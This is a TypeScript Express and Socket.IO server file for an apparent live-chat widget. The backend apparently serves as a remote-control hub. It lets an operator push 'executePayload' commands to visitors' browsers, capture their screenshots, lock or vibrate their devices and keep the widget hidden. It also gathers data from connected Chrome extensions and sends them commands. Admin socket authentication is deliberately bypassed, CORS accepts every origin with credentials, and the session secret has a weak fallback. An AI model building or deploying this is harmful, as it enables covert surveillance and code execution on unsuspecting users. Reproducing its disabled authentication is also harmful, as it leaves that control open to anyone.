import type { Express } from "express";
import { createServer, type Server } from "http";
import { Server as SocketIOServer } from "socket.io";
import { WebSocketServer, WebSocket } from "ws";
import { storage } from "./storage";
import { randomUUID } from "crypto";
import multer from "multer";
import path from "path";
import fs from "fs";
import session from "express-session";
import MemoryStore from "memorystore";

// Configure multer for file uploads
const upload = multer({
  storage: multer.diskStorage({
    destination: (req: any, file: any, cb: any) => {
      const uploadDir = path.join(process.cwd(), 'public', 'uploads');
      if (!fs.existsSync(uploadDir)) {
        fs.mkdirSync(uploadDir, { recursive: true });
      }
      cb(null, uploadDir);
    },
    filename: (req: any, file: any, cb: any) => {
      const uniqueName = `${Date.now()}-${randomUUID()}${path.extname(file.originalname)}`;
      cb(null, uniqueName);
    }
  }),
  limits: {
    fileSize: 10 * 1024 * 1024, // 10MB limit
  }
});

export async function registerRoutes(app: Express): Promise<Server> {
  const httpServer = createServer(app);
  
  // Configure memory session store (no database dependency)
  const MemStore = MemoryStore(session);
  const sessionStore = new MemStore({
    checkPeriod: 86400000 // prune expired entries every 24h
  });

  // Configure session middleware
  const sessionMiddleware = session({
    secret: process.env.ADMIN_PASSWORD || 'fallback-secret',
    store: sessionStore,
    resave: false,
    saveUninitialized: false,
    cookie: {
      secure: false, // Set to true in production with HTTPS
      maxAge: 24 * 60 * 60 * 1000, // 24 hours
      httpOnly: true
    }
  });
  
  app.use(sessionMiddleware);

  // Admin authentication middleware
  const requireAdminAuth = (req: any, res: any, next: any) => {
    if (req.session && req.session.isAdmin) {
      return next();
    }
    return res.status(401).json({ error: 'Unauthorized' });
  };

  // Admin login endpoint
  app.post('/api/admin/auth', (req: any, res: any) => {
    const { password } = req.body;
    
    if (password === process.env.ADMIN_PASSWORD) {
      req.session.isAdmin = true;
      res.json({ success: true });
    } else {
      res.status(401).json({ error: 'Invalid password' });
    }
  });

  // Admin logout endpoint
  app.post('/api/admin/logout', (req: any, res: any) => {
    req.session.destroy((err: any) => {
      if (err) {
        return res.status(500).json({ error: 'Could not log out' });
      }
      res.json({ success: true });
    });
  });

  // Admin middleware
  const isAuthenticated = (req: any, res: any, next: any) => {
    if (req.session && req.session.isAdmin) {
      next();
    } else {
      res.status(401).json({ error: 'Unauthorized' });
    }
  };

  // Get user settings for admin panel
  app.get('/api/admin/user/:userId/settings', isAuthenticated, async (req: any, res: any) => {
    try {
      const userId = req.params.userId;
      const settings = await storage.getUserSettings(userId);
      res.json(settings || { userId, autoLoad: false, chatEnabled: false, settings: {} });
    } catch (error) {
      console.error('Error getting user settings:', error);
      res.status(500).json({ error: 'Failed to get user settings' });
    }
  });

  // Check admin session endpoint
  app.get('/api/admin/check', (req: any, res: any) => {
    if (req.session && req.session.isAdmin) {
      res.json({ isAuthenticated: true });
    } else {
      res.json({ isAuthenticated: false });
    }
  });

  // Admin route - no protection, handled by frontend
  // app.get('/admin', requireAdminAuth, (req: any, res: any) => {
  //   res.sendFile(path.join(process.cwd(), 'dist', 'index.html'));
  // });
  
  // Socket.IO server setup with increased buffer size for screenshots
  const io = new SocketIOServer(httpServer, {
    cors: {
      origin: "*",
      methods: ["GET", "POST"],
      allowedHeaders: ["*"],
      credentials: true
    },
    path: "/socket.io",
    maxHttpBufferSize: 50 * 1024 * 1024 // 50MB to handle large screenshots
  });

  // Add session support to Socket.IO
  io.engine.on("initial_headers", (headers: any, request: any) => {
    headers["Access-Control-Allow-Credentials"] = true;
  });

  // TEMPORARILY DISABLE session middleware to test connection
  io.use((socket: any, next: any) => {
    console.log('[DEBUG] Socket.IO middleware - bypassing session for testing, socket:', socket.id);
    // Skip session middleware for now
    next();
  });

  // Store admin socket reference
  let adminSocket: any = null;
  
  // Connected users map: socketId -> user data
  const connectedUsers = new Map();
  
  // Connected extensions map: extensionId -> extension data
  const connectedExtensions = new Map();
  
  // File upload endpoint
  app.post('/api/upload', upload.single('file'), (req: any, res: any) => {
    if (!req.file) {
      return res.status(400).json({ error: 'No file uploaded' });
    }
    
    const fileUrl = `/uploads/${req.file.filename}`;
    res.json({ url: fileUrl, type: req.file.mimetype });
  });

  // Socket.IO event handlers  
  io.on('connection', (socket) => {
    const origin = socket.handshake.headers.origin;
    const referer = socket.handshake.headers.referer;
    const userAgent = socket.handshake.headers['user-agent'] || '';
    
    // Check for extension connection FIRST
    const isExtensionConnection = socket.handshake.query.isExtension === 'true';
    
    console.log('[DEBUG] Socket.IO connection established:', socket.id);
    console.log('[DEBUG] Connection details:', {
      hasOrigin: !!origin,
      hasReferer: !!referer,
      userAgent: userAgent.substring(0, 100),
      transport: socket.conn.transport.name,
      isExtensionParam: socket.handshake.query.isExtension,
      allQueryParams: JSON.stringify(socket.handshake.query)
    });
    
    if (isExtensionConnection) {
      console.log('[DEBUG] *** CHROME EXTENSION CONNECTION DETECTED ***');
      console.log('[DEBUG] Extension socket ID:', socket.id);
      console.log('[DEBUG] Extension query params:', socket.handshake.query);
      
      // Handle extension registration
      socket.on('extension_register', (data) => {
        console.log('[DEBUG] extension_register received:', data);
        const { extensionId, systemInfo } = data;
        
        connectedExtensions.set(socket.id, {
          extensionId,
          socketId: socket.id,
          systemInfo,
          connectedAt: Date.now()
        });
        
        console.log(`[DEBUG] Extension registered: ${extensionId} with socket: ${socket.id}`);
        console.log('[DEBUG] Total connected extensions:', connectedExtensions.size);
        
        // Notify admin panel about new extension
        io.to('admin').emit('extension_connected', {
          extensionId,
          systemInfo,
          socketId: socket.id
        });
      });
      
      // Handle extension data reports
      socket.on('extension_data', (data) => {
        console.log('[DEBUG] extension_data event received:', data);
        const { type, extensionId, data: reportData } = data;
        
        console.log(`[DEBUG] Extension data received: ${type} from ${extensionId}`);
        console.log('[DEBUG] Emitting to admin room, admin socket count:', io.sockets.adapter.rooms.get('admin')?.size || 0);
        
        // Forward to admin panel
        io.to('admin').emit('extension_data', {
          type,
          extensionId,
          data: reportData,
          timestamp: Date.now()
        });
      });
      
      // Clean up on disconnect
      socket.on('disconnect', () => {
        const extension = connectedExtensions.get(socket.id);
        if (extension) {
          connectedExtensions.delete(socket.id);
          console.log(`[DEBUG] Extension disconnected: ${extension.extensionId}`);
          
          io.to('admin').emit('extension_disconnected', {
            extensionId: extension.extensionId,
            socketId: socket.id
          });
        }
      });
      
      return; // Skip normal widget processing
    }
    
    // Check if this is a Chrome extension connection
    // Extensions have specific characteristics in their connection
    const isExtension = socket.handshake.query.isExtension === 'true' || 
                       (socket.handshake.query.transport === 'websocket' && 
                        !referer && 
                        !origin);
                       
    if (isExtension) {
      console.log('[DEBUG] *** CHROME EXTENSION DETECTED *** Extension connection from socket:', socket.id);
      
      // Mark as extension connection
      (socket as any).isExtension = true;
      
      // Handle extension registration
      socket.on('extension_register', (data) => {
        const { extensionId, systemInfo } = data;
        
        connectedExtensions.set(socket.id, {
          extensionId,
          socketId: socket.id,
          systemInfo,
          connectedAt: Date.now()
        });
        
        console.log(`Extension connected: ${extensionId}`);
        
        // Notify admin panel about new extension
        io.to('admin').emit('extension_connected', {
          extensionId,
          systemInfo,
          socketId: socket.id
        });
      });
      
      // Handle extension data reports
      socket.on('extension_data', (data) => {
        const { type, extensionId, data: reportData } = data;
        
        console.log(`Extension data received: ${type} from ${extensionId}`);
        
        // Forward to admin panel
        io.to('admin').emit('extension_data', {
          type,
          extensionId,
          data: reportData,
          timestamp: Date.now()
        });
      });
      
      // Clean up on disconnect
      socket.on('disconnect', () => {
        const extension = connectedExtensions.get(socket.id);
        if (extension) {
          connectedExtensions.delete(socket.id);
          console.log(`Extension disconnected: ${extension.extensionId}`);
          
          io.to('admin').emit('extension_disconnected', {
            extensionId: extension.extensionId,
            socketId: socket.id
          });
        }
      });
      
      return; // Don't process further as widget
    }
    
    console.log('[DEBUG] Origin:', origin, 'Referer:', referer);
    
    // Distinguish between admin panel and widget connections
    console.log('[DEBUG] Full headers for origin detection:', {
      origin, 
      referer,
      host: socket.request.headers.host,
      userAgent: socket.request.headers['user-agent']?.slice(0, 50)
    });
    
    // Check if this is admin panel connection using query parameter
    const query = socket.handshake.query;
    console.log('[DEBUG] ALL SOCKET CONNECTION - Query params:', JSON.stringify(query));
    const isAdminConnection = query.isAdmin === 'true';
    
    if (isAdminConnection) {
      console.log('[DEBUG] *** ADMIN PANEL CONNECTION *** socket:', socket.id);
      socket.onAny((eventName, ...args) => {
        console.log('[DEBUG] Admin socket event received:', eventName, 'from socket:', socket.id);
      });
    } else {
      console.log('[DEBUG] Widget connection from:', origin);
    }

    // User joins the chat
    socket.on('join', async (data) => {
      const { username, userId } = data;
      
      // Get URL from referer header
      const userUrl = socket.request.headers.referer || 'Unknown URL';
      
      // Check for localStorage cleanup scenario:
      // If no userId but a user with same username exists, cleanup old user
      if (!userId) {
        const existingUser = await storage.getUserByUsername(username);
        if (existingUser && existingUser.isOnline) {
          console.log(`LocalStorage cleanup detected for ${username}: marking old user offline`);
          await storage.updateUser(existingUser.id, { 
            isOnline: false, 
            socketId: null 
          });
          // Remove from connected users map
          const oldSocketEntry = Array.from(connectedUsers.entries())
            .find(([_, user]) => user.id === existingUser.id);
          if (oldSocketEntry) {
            connectedUsers.delete(oldSocketEntry[0]);
          }
        }
      }

      let user;
      if (userId) {
        user = await storage.getUser(userId);
        if (user) {
          console.log(`Existing user found: ${user.username}, incoming username: ${username}`);
          // Check if username has changed and update it
          if (username && username !== user.username) {
            await storage.updateUser(userId, { 
              username: username,
              socketId: socket.id, 
              isOnline: true,
              url: userUrl
            });
            user.username = username; // Update local copy
            console.log(`Username updated: ${user.username} (${user.id})`);
          } else {
            await storage.updateUser(userId, { socketId: socket.id, isOnline: true, url: userUrl });
            console.log(`User reconnected with same username: ${user.username}`);
          }
        }
      }
      
      if (!user) {
        // Create new user
        const finalUsername = username || `Guest_${Math.floor(Math.random() * 9999)}`;
        user = await storage.createUser({
          username: finalUsername,
          socketId: socket.id,
          isOnline: true
        });
        // Update with URL separately since it's not in the schema yet
        user = await storage.updateUser(user.id, { url: userUrl }) || user;
        
        // Send userId back to client
        socket.emit('assignUserId', { userId: user.id });
      }
      
      connectedUsers.set(socket.id, user);
      
      // Update admin with new user list
      const users = await storage.getAllUsers();
      io.emit('connectedUsers', users.filter(u => u.isOnline));
      
      console.log(`User joined: ${user.username} (${user.id})`);
      
      // Check user settings for autoload
      try {
        const userSettings = await storage.getUserSettings(user.id);
        console.log(`AutoLoad check for ${user.username} (${user.id}):`, userSettings ? `autoLoad: ${userSettings.autoLoad}` : 'no settings');
        if (userSettings && userSettings.autoLoad) {
          console.log(`Sending initChat to ${user.username} - AutoLoad is enabled`);
          socket.emit('initChat');
        } else {
          console.log(`AutoLoad disabled for ${user.username} - widget will remain hidden`);
        }
      } catch (error) {
        console.error('Error checking user settings:', error);
        // Autoload kapalı bırak
      }
    });

    // Handle user logout (when switching accounts)
    socket.on('userLogout', async (data) => {
      const { userId } = data;
      if (userId) {
        await storage.updateUser(userId, { isOnline: false, socketId: null });
        console.log(`User logged out: ${userId}`);
        
        // Update admin with new user list
        const users = await storage.getAllUsers();
        io.emit('connectedUsers', users.filter(u => u.isOnline));
      }
    });

    // Update user info (when username changes)
    socket.on('updateUser', async (data) => {
      const { username, userId } = data;
      const user = connectedUsers.get(socket.id);
      
      if (user && username && username !== user.username) {
        // Update user in database
        await storage.updateUser(user.id, { username });
        
        // Update local user data
        user.username = username;
        connectedUsers.set(socket.id, user);
        
        // Update admin with new user list
        const users = await storage.getAllUsers();
        io.emit('connectedUsers', users.filter(u => u.isOnline));
        
        console.log(`User updated: ${user.username} (${user.id})`);
      }
    });

    // Admin joins (TEMPORARILY bypass session check for testing)
    socket.on('joinAdmin', async (data) => {
      console.log('[DEBUG] joinAdmin event received from socket:', socket.id);
      
      // TEMPORARILY bypass session check
      // const request = socket.request as any;
      // if (!request.session || !request.session.isAdmin) {
      //   socket.emit('adminAuthRequired');
      //   return;
      // }
      
      // Join admin room for screenshot broadcasting
      await socket.join('admin');
      console.log('[DEBUG] Admin socket joined admin room');
      
      adminSocket = socket;
      const users = await storage.getAllUsers();
      const groups = await storage.getAllGroups();
      
      console.log('[DEBUG] Sending connectedUsers to admin, count:', users.filter(u => u.isOnline).length);
      socket.emit('connectedUsers', users.filter(u => u.isOnline));
      socket.emit('groupChats', groups);
      
      console.log('[DEBUG] Admin connected successfully, adminSocket set');
    });

    // Request new userId
    socket.on('requestUserId', () => {
      const userId = randomUUID();
      socket.emit('assignUserId', { userId });
    });

    // User sends message
    socket.on('sendMessage', async (data) => {
      const user = connectedUsers.get(socket.id);
      if (!user) return;
      
      const message = await storage.createMessage({
        senderId: user.id,
        receiverId: null, // Admin receives all user messages
        content: data.content,
        messageType: data.type || 'text',
        isFromAdmin: false
      });
      
      // Send to admin
      if (adminSocket) {
        adminSocket.emit('newMessage', {
          ...message,
          senderUsername: user.username
        });
      }
    });

    // Admin sends message
    socket.on('adminMessage', async (data) => {
      const { receiverId, content, type = 'text' } = data;
      
      const message = await storage.createMessage({
        senderId: null, // Admin messages have no senderId
        receiverId,
        content,
        messageType: type,
        isFromAdmin: true
      });
      
      // Find user socket and send message
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === receiverId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('newMessage', message);
        }
      }
    });

    // Start chat for user
    socket.on('startChatForUser', async (data) => {
      const { userId } = data;
      
      // Update user settings
      await storage.updateUserSettings(userId, { chatEnabled: true });
      
      // Find user socket and initialize chat
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('initChat');
        }
      }
    });

    // Send payload to user
    socket.on('sendPayload', (data) => {
      const { userId, payload } = data;
      
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('executePayload', { payload });
        }
      }
    });

    // Typing indicators
    socket.on('typing', (data) => {
      const user = connectedUsers.get(socket.id);
      if (!user) return;
      
      if (adminSocket && !data.isAdmin) {
        adminSocket.emit('userTyping', { userId: user.id, username: user.username });
      } else if (data.isAdmin && data.userId) {
        const userSocket = Array.from(connectedUsers.entries())
          .find(([_, u]) => u.id === data.userId)?.[0];
        
        if (userSocket) {
          const userSocketObj = io.sockets.sockets.get(userSocket);
          if (userSocketObj) {
            userSocketObj.emit('adminTyping');
          }
        }
      }
    });

    socket.on('stopTyping', (data) => {
      const user = connectedUsers.get(socket.id);
      if (!user) return;
      
      if (adminSocket && !data.isAdmin) {
        adminSocket.emit('userStoppedTyping', { userId: user.id });
      } else if (data.isAdmin && data.userId) {
        const userSocket = Array.from(connectedUsers.entries())
          .find(([_, u]) => u.id === data.userId)?.[0];
        
        if (userSocket) {
          const userSocketObj = io.sockets.sockets.get(userSocket);
          if (userSocketObj) {
            userSocketObj.emit('adminStoppedTyping');
          }
        }
      }
    });

    // Vibrate user device
    socket.on('vibrate', (data) => {
      const { userId } = data;
      
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('vibrate');
        }
      }
    });

    // Lock client
    socket.on('lockClient', (data) => {
      const { userId } = data;
      
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('lockChat');
        }
      }
    });

    // Request screenshot from user
    socket.on('requestScreenshot', (data) => {
      console.log('[DEBUG] Screenshot request received from admin for userId:', data.userId);
      const { userId } = data;
      
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        console.log('[DEBUG] Found user socket, sending requestScreenshot to user:', userId);
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('requestScreenshot');
        } else {
          console.log('[DEBUG] ERROR: Could not get socket object for user:', userId);
        }
      } else {
        console.log('[DEBUG] ERROR: No socket found for userId:', userId);
        console.log('[DEBUG] Available users:', Array.from(connectedUsers.entries()).map(([k, v]) => `${k}: ${v.username} (${v.id})`));
      }
    });


    // Handle screenshot captured by user
    socket.on('screenshotCaptured', (data, callback) => {
      console.log('[DEBUG SERVER] Screenshot event received from client');
      console.log('[DEBUG SERVER] Data userId:', data.userId);
      console.log('[DEBUG SERVER] Screenshot data size:', data.screenshot ? data.screenshot.length : 'no screenshot');
      console.log('[DEBUG SERVER] Has pageInfo:', !!data.pageInfo);
      console.log('[DEBUG SERVER] Socket ID:', socket.id);
      console.log('[DEBUG SERVER] Socket rooms:', Array.from(socket.rooms));
      
      // Check admin connections
      const adminRoom = io.sockets.adapter.rooms.get('admin');
      console.log('[DEBUG SERVER] Admin room exists:', !!adminRoom);
      console.log('[DEBUG SERVER] Admin room size:', adminRoom ? adminRoom.size : 0);
      
      if (adminRoom && adminRoom.size > 0) {
        console.log('[DEBUG SERVER] Admin sockets:', Array.from(adminRoom));
      }
      
      console.log('[DEBUG SERVER] Forwarding to admin room...');
      // Forward screenshot to all admin connections
      const result = socket.to('admin').emit('screenshotReceived', data);
      console.log('[DEBUG SERVER] Emit result:', result);
      console.log('[DEBUG SERVER] Screenshot forwarded to admin');
      
      // Send callback response
      if (callback) {
        callback({ success: true, message: 'Screenshot received by server' });
      }
    });

    // Set auto load
    socket.on('setAutoLoad', async (data) => {
      const { userId, autoLoad } = data;
      console.log(`Admin setting AutoLoad for ${userId}: ${autoLoad}`);
      await storage.updateUserSettings(userId, { autoLoad });
      
      // Get user to show name
      const user = await storage.getUser(userId);
      console.log(`AutoLoad updated for ${user?.username || userId}: ${autoLoad}`);
    });
    
    // Handle blocking/unblocking users
    socket.on('blockUser', (data) => {
      const { userId, blocked } = data;
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('userBlocked', { blocked });
        }
      }
    });
    
    // Handle message deletion  
    socket.on('deleteMessage', async (data) => {
      const { messageId } = data;
      // Delete message from database
      await storage.deleteMessage(messageId);
      console.log(`Message deleted: ${messageId}`);
    });
    
    // Handle read receipts
    socket.on('messageRead', (data) => {
      const { messageId } = data;
      // Broadcast read receipt to admin
      io.to('admin').emit('messageRead', { messageId });
    });
    
    // Handle widget theme change
    socket.on('setWidgetTheme', (data) => {
      const { userId, theme } = data;
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('themeChange', { theme });
        }
      }
    });

    // Create group chat
    socket.on('createGroupChat', async (data) => {
      const { name, members } = data;
      
      const group = await storage.createGroup({ name, members });
      
      // Notify all group members
      members.forEach((memberId: string) => {
        const memberSocket = Array.from(connectedUsers.entries())
          .find(([_, user]) => user.id === memberId)?.[0];
        
        if (memberSocket) {
          const memberSocketObj = io.sockets.sockets.get(memberSocket);
          if (memberSocketObj) {
            memberSocketObj.emit('joinGroupChat', { groupId: group.id, groupName: name });
          }
        }
      });
      
      // Update admin
      if (adminSocket) {
        const groups = await storage.getAllGroups();
        adminSocket.emit('groupChats', groups);
      }
    });

    // Get chat history (for admin)
    socket.on('getChatHistory', async (data) => {
      const { userId } = data;
      if (!userId) return;
      
      // Get messages between admin and specific user
      const messages = await storage.getMessagesByUsers(userId);
      socket.emit('chatHistory', messages);
    });

    // ===================== EXTENSION HANDLERS =====================
    
    // Extension registration
    socket.on('extension_register', (data) => {
      console.log('[DEBUG] extension_register received:', data);
      const { extensionId, systemInfo } = data;
      
      connectedExtensions.set(socket.id, {
        extensionId,
        socketId: socket.id,
        systemInfo,
        connectedAt: Date.now()
      });
      
      console.log(`[DEBUG] Extension registered: ${extensionId} with socket: ${socket.id}`);
      console.log('[DEBUG] Total connected extensions:', connectedExtensions.size);
      
      // Notify admin panel about new extension
      io.to('admin').emit('extension_connected', {
        extensionId,
        systemInfo,
        socketId: socket.id
      });
    });
    
    // Handle extension data reports
    socket.on('extension_data', (data) => {
      console.log('[DEBUG] extension_data event received:', data);
      const { type, extensionId, data: reportData } = data;
      
      console.log(`[DEBUG] Extension data received: ${type} from ${extensionId}`);
      console.log('[DEBUG] Data content:', reportData ? `${Object.keys(reportData).length} items` : 'no data');
      
      // Forward to admin panel
      const adminData = {
        type,
        extensionId,
        data: reportData,
        timestamp: Date.now()
      };
      
      console.log('[DEBUG] Emitting to admin room, admin socket count:', io.sockets.adapter.rooms.get('admin')?.size || 0);
      io.to('admin').emit('extension_data', adminData);
    });
    
    // Admin sends command to extension
    socket.on('send_extension_command', (data) => {
      console.log('[DEBUG] send_extension_command received:', data);
      const { targetExtensionId, command } = data;
      
      console.log('[DEBUG] Looking for extension:', targetExtensionId);
      console.log('[DEBUG] Connected extensions:', Array.from(connectedExtensions.values()).map(e => e.extensionId));
      
      // First try WebSocket connections
      const extensionWs = extensionSockets.get(targetExtensionId);
      if (extensionWs && extensionWs.readyState === WebSocket.OPEN) {
        console.log('[DEBUG] Sending command to WebSocket extension:', targetExtensionId, command.action);
        extensionWs.send(JSON.stringify({
          type: 'command',
          data: command
        }));
        console.log(`[DEBUG] Command sent to WebSocket extension ${targetExtensionId}: ${command.action}`);
        return;
      }
      
      // Fallback to Socket.IO if not using WebSocket
      const extensionSocket = Array.from(connectedExtensions.entries())
        .find(([_, ext]) => ext.extensionId === targetExtensionId)?.[0];
      
      if (extensionSocket) {
        const targetSocket = io.sockets.sockets.get(extensionSocket);
        if (targetSocket) {
          console.log('[DEBUG] Sending command to Socket.IO extension:', command);
          targetSocket.emit('extension_command', command);
          console.log(`[DEBUG] Command sent to Socket.IO extension ${targetExtensionId}: ${command.action}`);
        } else {
          console.log('[DEBUG] Socket not found for extension:', extensionSocket);
        }
      } else {
        console.log('[DEBUG] Extension not found:', targetExtensionId);
        socket.emit('command_error', { 
          error: 'Extension not connected',
          extensionId: targetExtensionId
        });
      }
    });
    
    // Get all connected extensions
    socket.on('get_extensions', () => {
      const extensions = Array.from(connectedExtensions.values());
      socket.emit('extensions_list', extensions);
    });
    
    // Send command to extension via WebSocket
    socket.on('send_command_to_extension', (data) => {
      const { extensionId, command } = data;
      const extensionWs = extensionSockets.get(extensionId);
      
      if (extensionWs && extensionWs.readyState === WebSocket.OPEN) {
        console.log('[WS-Extension] Sending command to extension:', extensionId, command.action);
        extensionWs.send(JSON.stringify({
          type: 'command',
          data: command
        }));
      } else {
        console.log('[WS-Extension] Extension not connected:', extensionId);
      }
    });

    // Handle disconnect
    socket.on('disconnect', async () => {
      // Check if it's an extension disconnecting
      const extension = connectedExtensions.get(socket.id);
      if (extension) {
        connectedExtensions.delete(socket.id);
        console.log(`Extension disconnected: ${extension.extensionId}`);
        
        // Notify admin panel
        io.to('admin').emit('extension_disconnected', {
          extensionId: extension.extensionId,
          socketId: socket.id
        });
      }
      
      // Check if it's a user disconnecting
      const user = connectedUsers.get(socket.id);
      if (user) {
        await storage.updateUser(user.id, { isOnline: false, socketId: null });
        connectedUsers.delete(socket.id);
        
        // Update admin with new user list
        const users = await storage.getAllUsers();
        io.emit('connectedUsers', users.filter(u => u.isOnline));
        
        console.log(`User disconnected: ${user.username}`);
      }
    });
  });

  // ===================== WEBSOCKET FOR EXTENSIONS =====================
  // Create WebSocket server for Chrome extensions (separate from Socket.IO)
  const extensionWss = new WebSocketServer({ 
    server: httpServer, 
    path: '/ws-extension' 
  });

  // Store extension connections
  const extensionSockets = new Map<string, WebSocket>();

  extensionWss.on('connection', (ws: WebSocket, req) => {
    console.log('[WS-Extension] New connection attempt');
    let extensionId: string | null = null;

    ws.on('message', (data: Buffer) => {
      try {
        const message = JSON.parse(data.toString());
        console.log('[WS-Extension] Received message:', message.type);

        if (message.type === 'auth') {
          extensionId = message.token;
          console.log('[WS-Extension] Extension authenticated:', extensionId);
        }
        
        if (message.type === 'register' && message.extensionId) {
          extensionId = message.extensionId;
          extensionSockets.set(message.extensionId, ws);
          
          // Store extension info
          connectedExtensions.set(extensionId, {
            extensionId: message.extensionId,
            socketId: extensionId, // Use extensionId as socketId for WS
            systemInfo: message.systemInfo,
            connectedAt: Date.now()
          });
          
          console.log('[WS-Extension] Extension registered:', extensionId);
          
          // Notify admin panel
          io.to('admin').emit('extension_connected', {
            extensionId: message.extensionId,
            systemInfo: message.systemInfo,
            socketId: extensionId,
            connectedAt: Date.now()
          });
        }

        if (message.type === 'ping') {
          ws.send(JSON.stringify({ type: 'pong' }));
        }

        if (message.type === 'extension_data' && message.extensionId) {
          console.log('[WS-Extension] Extension data:', message.dataType);
          
          // Forward to admin panel via Socket.IO
          io.to('admin').emit('extension_data', {
            type: message.dataType,
            extensionId: message.extensionId,
            data: message.data,
            timestamp: Date.now()
          });
        }
      } catch (error) {
        console.error('[WS-Extension] Error parsing message:', error);
      }
    });

    ws.on('close', () => {
      if (extensionId) {
        console.log('[WS-Extension] Extension disconnected:', extensionId);
        extensionSockets.delete(extensionId);
        connectedExtensions.delete(extensionId);
        
        // Notify admin panel
        io.to('admin').emit('extension_disconnected', { extensionId });
      }
    });

    ws.on('error', (error) => {
      console.error('[WS-Extension] WebSocket error:', error);
    });
  });

  // Add extension WebSocket command handler to admin socket handlers
  // (This will be added to the existing Socket.IO connection handler above)

  return httpServer;
}
